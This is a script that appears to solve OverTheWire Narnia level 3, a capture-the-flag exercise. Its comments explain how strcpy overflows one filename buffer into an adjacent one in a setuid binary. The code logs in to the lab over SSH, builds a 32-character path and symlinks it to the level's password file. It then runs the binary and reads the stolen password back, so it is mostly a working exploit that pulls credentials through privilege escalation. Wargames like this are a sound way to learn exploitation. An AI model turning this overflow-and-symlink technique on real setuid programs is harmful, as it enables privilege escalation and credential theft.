// OverTheWire Narnia level 3 -> 4: strcpy(ifile, argv[1]) overflows ifile[32]
// into the adjacent ofile[16]. They are contiguous with a single null at the
// end, so `ifile` reads back as the whole argv[1] (source path) while `ofile`
// reads back as argv[1][32:] (the destination). The binary is setuid narnia4,
// so open(ifile, O_RDONLY) follows a symlink to /etc/narnia_pass/narnia4 as
// narnia4 and read() pulls the flag. Pick a 32-char source prefix whose
// "tmp/n3out" entry is that symlink; the 9-char overflow "/tmp/n3out" becomes
// ofile (O_RDWR) and the setuid write() lands the flag there for narnia3 to
// read. The garbage after the flag is the uninitialised tail of buf[32]:
// read() got ~11 bytes but write() always sends 31.
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia3", "PASSWORD", port)

// 32-char source path (fills ifile exactly).
let dir = "/tmp/" + "A" * 27
ssh_exec(s, "mkdir -p " + dir + "/tmp")
ssh_exec(s, "ln -sf /etc/narnia_pass/narnia4 " + dir + "/tmp/n3out")
ssh_exec(s, "touch /tmp/n3out && chmod 666 /tmp/n3out")

let r = ssh_exec(s, "/narnia/narnia3 " + dir + "/tmp/n3out")
print(r.stdout)
if r.stderr != "" then
    print("stderr: " + r.stderr)
end

let flag = ssh_exec(s, "cat /tmp/n3out")
print("flag: " + flag.stdout)

ssh_close(s)
